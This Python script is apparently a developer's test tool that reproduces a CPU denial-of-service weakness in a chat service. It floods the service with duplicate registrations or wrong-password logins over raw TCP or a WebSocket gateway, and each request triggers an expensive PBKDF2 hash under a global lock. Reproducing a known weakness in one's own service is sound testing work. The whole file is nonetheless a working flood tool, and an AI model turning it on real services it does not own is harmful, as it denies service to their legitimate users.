#!/usr/bin/env python3
"""Sustained authentication flood for ChatService.

Every register/login request the server receives triggers a full PBKDF2
password hash (210000 HMAC-SHA256 iterations), and the server executes that
hash while holding its global authStateMutex_. A flood of concurrent auth
requests therefore pins every worker thread and starves all other users:
this is the CPU-denial-of-service attack surface of the current architecture.

This tool reproduces the attack as a controlled, safe test:

  * register mode (default) sends {"type":"register", ...} with an existing
    username. Every request pays the full PBKDF2 cost, then the INSERT
    collides on the username unique constraint and fails -- no account is
    created and the database is left unchanged.
  * login mode sends {"type":"login", ...} with an existing username and a
    wrong password. Every request pays the full PBKDF2 verification cost,
    then fails the password check -- again nothing is written.

Run it while watching the server console (or from your phone) to observe the
freeze. Stop it with Ctrl-C at any time. Note that the server keeps draining
queued auth requests after the flood stops, so recovery can outlast the
flood duration by a wide margin.
"""

from __future__ import annotations

import argparse
import asyncio
import base64
import json
import os
import sys
import time
from dataclasses import dataclass, field
from typing import Any


def positive_int(value: str) -> int:
    parsed = int(value)
    if parsed <= 0:
        raise argparse.ArgumentTypeError("must be greater than zero")
    return parsed


def nonnegative_float(value: str) -> float:
    parsed = float(value)
    if parsed < 0:
        raise argparse.ArgumentTypeError("must be zero or greater")
    return parsed


def positive_float(value: str) -> float:
    parsed = float(value)
    if parsed <= 0:
        raise argparse.ArgumentTypeError("must be greater than zero")
    return parsed


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description=(
            "Flood ChatService with register/login requests that each trigger "
            "a full PBKDF2 hash under the global auth mutex, freezing every "
            "worker thread. No accounts are created."
        )
    )
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=positive_int, default=8888)
    parser.add_argument(
        "--username",
        required=True,
        help=(
            "an EXISTING username; register requests for it fail on the "
            "unique-constraint INSERT and login requests fail the password "
            "check, so no data is written"
        ),
    )
    parser.add_argument(
        "--mode",
        choices=("register", "login"),
        default="register",
        help="register: duplicate registrations; login: wrong-password logins",
    )
    parser.add_argument("--connections", type=positive_int, default=100)
    parser.add_argument(
        "--duration",
        type=positive_float,
        default=30.0,
        help="seconds to keep flooding before closing all sockets",
    )
    parser.add_argument(
        "--request-interval",
        type=nonnegative_float,
        default=0.0,
        help="per-connection pause between requests (0 = as fast as possible)",
    )
    parser.add_argument("--connect-timeout", type=positive_float, default=5.0)
    parser.add_argument(
        "--response-timeout",
        type=positive_float,
        default=5.0,
        help=(
            "how long to wait for a response before counting a timeout; "
            "timeouts are non-fatal, the flood keeps sending"
        ),
    )
    parser.add_argument(
        "--fire-and-forget",
        action="store_true",
        help=(
            "do not wait for a response before sending the next request; "
            "a background task drains responses. Saturates the server with "
            "offered load and is what actually pins every worker thread."
        ),
    )
    parser.add_argument(
        "--ws",
        action="store_true",
        help=(
            "speak WebSocket instead of raw TCP: connect through the ws-gateway "
            "bridge, which forwards register/login messages verbatim to the "
            "chat server. Requires --origin; forces --fire-and-forget, which "
            "is the DoS-relevant mode."
        ),
    )
    parser.add_argument("--ws-path", default="/ws", help="WebSocket upgrade path")
    parser.add_argument(
        "--origin",
        help=(
            "Origin header value for the WebSocket upgrade; must exactly match "
            "an entry of the gateway's WS_ALLOWED_ORIGINS"
        ),
    )
    parser.add_argument(
        "--tls",
        action="store_true",
        help="use TLS for the WebSocket connection (wss://)",
    )
    parser.add_argument(
        "--insecure",
        action="store_true",
        help="skip TLS certificate verification (with --tls)",
    )
    parser.add_argument("--password", default="flood-wrong-password-123")
    parser.add_argument("--display-name", default="flood")
    parser.add_argument(
        "--log-level",
        choices=("DEBUG", "INFO", "WARNING", "ERROR"),
        default="INFO",
    )
    return parser


@dataclass
class Stats:
    connects_ok: int = 0
    connects_failed: int = 0
    requests_sent: int = 0
    responses_received: int = 0
    timeouts: int = 0
    read_errors: int = 0
    write_errors: int = 0
    latencies_ms: list[float] = field(default_factory=list)
    elapsed_s: float = 0.0


def build_request(args: argparse.Namespace) -> str:
    if args.mode == "login":
        return json.dumps(
            {
                "type": "login",
                "username": args.username,
                "password": args.password,
            },
            ensure_ascii=False,
        )
    return json.dumps(
        {
            "type": "register",
            "username": args.username,
            "display_name": args.display_name,
            "password": args.password,
        },
        ensure_ascii=False,
    )


def build_ws_frame(payload: bytes, opcode: int = 0x1) -> bytes:
    """Encode a client-to-server WebSocket frame (FIN set, masked)."""
    mask = os.urandom(4)
    length = len(payload)
    header = bytearray([0x80 | opcode])
    if length < 126:
        header.append(0x80 | length)
    elif length < 65536:
        header.append(0x80 | 126)
        header.extend(length.to_bytes(2, "big"))
    else:
        header.append(0x80 | 127)
        header.extend(length.to_bytes(8, "big"))
    masked = bytes(
        value ^ mask[index % 4] for index, value in enumerate(payload)
    )
    return bytes(header) + mask + masked


async def read_exact(reader: asyncio.StreamReader, count: int) -> bytes:
    data = b""
    while len(data) < count:
        chunk = await reader.read(count - len(data))
        if not chunk:
            raise ConnectionError("connection closed mid-frame")
        data += chunk
    return data


async def read_ws_frame(
    reader: asyncio.StreamReader,
) -> tuple[int, bytes]:
    first, second = await read_exact(reader, 2)
    opcode = first & 0x0F
    length = second & 0x7F
    if length == 126:
        length = int.from_bytes(await read_exact(reader, 2), "big")
    elif length == 127:
        length = int.from_bytes(await read_exact(reader, 8), "big")
    mask = None
    if second & 0x80:
        mask = await read_exact(reader, 4)
    payload = await read_exact(reader, length)
    if mask is not None:
        payload = bytes(
            value ^ mask[index % 4] for index, value in enumerate(payload)
        )
    return opcode, payload


async def ws_handshake(
    reader: asyncio.StreamReader,
    writer: asyncio.StreamWriter,
    args: argparse.Namespace,
) -> None:
    key = base64.b64encode(os.urandom(16)).decode("ascii")
    request = (
        f"GET {args.ws_path} HTTP/1.1\r\n"
        f"Host: {args.host}:{args.port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n"
        f"Origin: {args.origin}\r\n"
        "User-Agent: auth_flood.py\r\n"
        "\r\n"
    )
    writer.write(request.encode("ascii"))
    await writer.drain()
    status_line = await asyncio.wait_for(
        reader.readline(), timeout=args.connect_timeout
    )
    if b" 101 " not in status_line:
        details = await reader.read(512)
        raise ConnectionError(
            "WebSocket upgrade rejected: "
            f"{status_line.decode('utf-8', 'replace').strip()} {details[:200]!r}"
        )
    while True:
        line = await reader.readline()
        if line in (b"\r\n", b"\n", b""):
            break


def tls_client_context(insecure: bool) -> Any:
    if not insecure:
        return True  # asyncio's default verified context
    import ssl

    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    return context


def percentile(values: list[float], percentile: float) -> float:
    if not values:
        return 0.0
    ordered = sorted(values)
    index = min(len(ordered) - 1, int(len(ordered) * percentile / 100.0))
    return ordered[index]


async def run_request_response(
    args: argparse.Namespace,
    reader: asyncio.StreamReader,
    writer: asyncio.StreamWriter,
    payload: bytes,
    stats: Stats,
    shutdown: asyncio.Event,
    deadline: float,
) -> None:
    while not (shutdown.is_set() or time.monotonic() >= deadline):
        try:
            writer.write(payload)
            await writer.drain()
        except (ConnectionError, OSError):
            stats.write_errors += 1
            return
        stats.requests_sent += 1
        sent_at = time.monotonic()
        try:
            line = await asyncio.wait_for(
                reader.readline(), timeout=args.response_timeout
            )
        except asyncio.TimeoutError:
            stats.timeouts += 1
            continue  # server is slow; keep the pressure on
        except (ConnectionError, OSError):
            stats.read_errors += 1
            return
        if not line:
            stats.read_errors += 1
            return
        stats.responses_received += 1
        stats.latencies_ms.append((time.monotonic() - sent_at) * 1000.0)
        if args.request_interval > 0:
            await asyncio.sleep(args.request_interval)


async def run_fire_and_forget(
    args: argparse.Namespace,
    reader: asyncio.StreamReader,
    writer: asyncio.StreamWriter,
    payload: bytes,
    stats: Stats,
    shutdown: asyncio.Event,
    deadline: float,
) -> None:
    drain_timeout = 0.2  # seconds; how long to wait for the send buffer to drain

    async def drain_responses() -> None:
        while True:
            try:
                line = await asyncio.wait_for(reader.readline(), timeout=1.0)
            except asyncio.TimeoutError:
                continue
            except (ConnectionError, OSError):
                stats.read_errors += 1
                return
            if not line:
                stats.read_errors += 1
                return
            stats.responses_received += 1

    drain_task = asyncio.create_task(drain_responses())
    try:
        while not (shutdown.is_set() or time.monotonic() >= deadline):
            writer.write(payload)
            try:
                await asyncio.wait_for(writer.drain(), timeout=drain_timeout)
            except asyncio.TimeoutError:
                # Send buffer full: the server is saturated and reading slowly.
                # Keep the deadline in mind, wait briefly, and retry.
                await asyncio.sleep(0.05)
                continue
            except (ConnectionError, OSError):
                stats.write_errors += 1
                return
            stats.requests_sent += 1
    finally:
        drain_task.cancel()
        try:
            await drain_task
        except asyncio.CancelledError:
            pass


async def tcp_flood_worker(
    args: argparse.Namespace,
    payload: bytes,
    stats: Stats,
    shutdown: asyncio.Event,
) -> None:
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(args.host, args.port),
            timeout=args.connect_timeout,
        )
    except (OSError, asyncio.TimeoutError):
        stats.connects_failed += 1
        return
    stats.connects_ok += 1

    deadline = time.monotonic() + args.duration
    try:
        if args.fire_and_forget:
            await run_fire_and_forget(
                args, reader, writer, payload, stats, shutdown, deadline
            )
        else:
            await run_request_response(
                args, reader, writer, payload, stats, shutdown, deadline
            )
    finally:
        writer.close()
        if not args.fire_and_forget:
            # Graceful close; safe here because the request-response loop keeps
            # the send buffer small. Fire-and-forget skips this: millions of
            # bytes may be queued and a graceful close would block until the
            # saturated server drains it all.
            try:
                await writer.wait_closed()
            except (ConnectionError, OSError):
                pass


async def ws_drain_reader(
    reader: asyncio.StreamReader,
    writer: asyncio.StreamWriter,
    stats: Stats,
) -> None:
    while True:
        try:
            opcode, payload = await asyncio.wait_for(
                read_ws_frame(reader), timeout=1.0
            )
        except asyncio.TimeoutError:
            continue
        except (ConnectionError, OSError):
            stats.read_errors += 1
            return
        if opcode == 0x9:  # ping -> masked pong
            try:
                writer.write(build_ws_frame(payload, opcode=0xA))
                await writer.drain()
            except (ConnectionError, OSError):
                stats.write_errors += 1
                return
        elif opcode == 0x8:  # close
            return
        elif opcode == 0x1:  # text
            stats.responses_received += 1
        # binary (0x2) and continuation (0x0) frames are ignored


async def ws_flood_worker(
    args: argparse.Namespace,
    payload: bytes,
    stats: Stats,
    shutdown: asyncio.Event,
) -> None:
    ssl_param = tls_client_context(args.insecure) if args.tls else None
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(args.host, args.port, ssl=ssl_param),
            timeout=args.connect_timeout,
        )
    except (OSError, asyncio.TimeoutError):
        stats.connects_failed += 1
        return
    try:
        await ws_handshake(reader, writer, args)
    except (ConnectionError, OSError, asyncio.TimeoutError):
        stats.connects_failed += 1
        writer.close()
        return
    stats.connects_ok += 1

    frame = build_ws_frame(payload)
    deadline = time.monotonic() + args.duration
    drain_task = asyncio.create_task(ws_drain_reader(reader, writer, stats))
    try:
        while not (shutdown.is_set() or time.monotonic() >= deadline):
            writer.write(frame)
            try:
                await asyncio.wait_for(writer.drain(), timeout=0.2)
            except asyncio.TimeoutError:
                # Send buffer full: the server is saturated and reading slowly.
                # Keep the deadline in mind, wait briefly, and retry.
                await asyncio.sleep(0.05)
                continue
            except (ConnectionError, OSError):
                stats.write_errors += 1
                return
            stats.requests_sent += 1
    finally:
        drain_task.cancel()
        try:
            await drain_task
        except asyncio.CancelledError:
            pass
        writer.close()


def flood_worker(
    args: argparse.Namespace,
    payload: bytes,
    stats: Stats,
    shutdown: asyncio.Event,
) -> Any:
    if args.ws:
        return ws_flood_worker(args, payload, stats, shutdown)
    return tcp_flood_worker(args, payload, stats, shutdown)


async def run_flood(args: argparse.Namespace) -> Stats:
    request_text = build_request(args)
    if args.ws:
        payload = request_text.encode("utf-8")
    else:
        payload = (request_text + "\n").encode("utf-8")
    if args.log_level == "INFO":
        print(
            json.dumps(
                {
                    "event": "flood_start",
                    "mode": args.mode,
                    "host": args.host,
                    "port": args.port,
                    "transport": "websocket" if args.ws else "tcp",
                    "connections": args.connections,
                    "duration": args.duration,
                    "fire_and_forget": args.fire_and_forget,
                    "username": args.username,
                }
            ),
            flush=True,
        )

    shutdown = asyncio.Event()
    stats = Stats()
    workers = [
        asyncio.create_task(flood_worker(args, payload, stats, shutdown))
        for _ in range(args.connections)
    ]

    started = time.monotonic()
    last_progress = time.monotonic()
    last_sent = 0
    try:
        while not all(task.done() for task in workers):
            done, _ = await asyncio.wait(
                workers, timeout=0.5, return_when=asyncio.FIRST_COMPLETED
            )
            now = time.monotonic()
            if args.log_level == "INFO" and now - last_progress >= 5.0:
                elapsed = now - started
                rate = (stats.requests_sent - last_sent) / (now - last_progress)
                print(
                    json.dumps(
                        {
                            "event": "progress",
                            "elapsed_s": round(elapsed, 1),
                            "requests_sent": stats.requests_sent,
                            "responses_received": stats.responses_received,
                            "timeouts": stats.timeouts,
                            "rate_per_s": round(rate, 1),
                            "latency_p50_ms": round(
                                percentile(stats.latencies_ms, 50.0), 2
                            ),
                        }
                    ),
                    flush=True,
                )
                last_progress = now
                last_sent = stats.requests_sent
            if done:
                await asyncio.sleep(0)
    except KeyboardInterrupt:
        print(
            json.dumps({"event": "interrupted", "message": "stopping flood"}),
            flush=True,
        )
    finally:
        shutdown.set()
        for task in workers:
            task.cancel()
        await asyncio.gather(*workers, return_exceptions=True)

    stats.elapsed_s = time.monotonic() - started
    return stats


def main() -> int:
    args = build_parser().parse_args()
    if args.ws and not args.origin:
        print(
            "error: --ws requires --origin (an exact WS_ALLOWED_ORIGINS value)",
            file=sys.stderr,
        )
        return 2
    if args.tls and not args.ws:
        print("error: --tls only applies with --ws", file=sys.stderr)
        return 2
    if args.ws and not args.fire_and_forget:
        print(
            "note: --ws forces --fire-and-forget (request-response over "
            "WebSocket is not supported)",
            file=sys.stderr,
        )
        args.fire_and_forget = True
    try:
        stats = asyncio.run(run_flood(args))
    except KeyboardInterrupt:
        print("interrupted", file=sys.stderr)
        return 130

    summary: dict[str, Any] = {
        "event": "flood_complete",
        "mode": args.mode,
        "elapsed_s": round(stats.elapsed_s, 2),
        "connections_ok": stats.connects_ok,
        "connections_failed": stats.connects_failed,
        "requests_sent": stats.requests_sent,
        "responses_received": stats.responses_received,
        "timeouts": stats.timeouts,
        "read_errors": stats.read_errors,
        "write_errors": stats.write_errors,
        "request_rate_per_s": round(
            stats.requests_sent / stats.elapsed_s if stats.elapsed_s else 0.0, 1
        ),
        "latency_p50_ms": round(percentile(stats.latencies_ms, 50.0), 2),
        "latency_p95_ms": round(percentile(stats.latencies_ms, 95.0), 2),
        "latency_max_ms": round(max(stats.latencies_ms, default=0.0), 2),
    }
    print(json.dumps(summary, ensure_ascii=False), file=sys.stderr)
    print(json.dumps(summary, ensure_ascii=False), flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())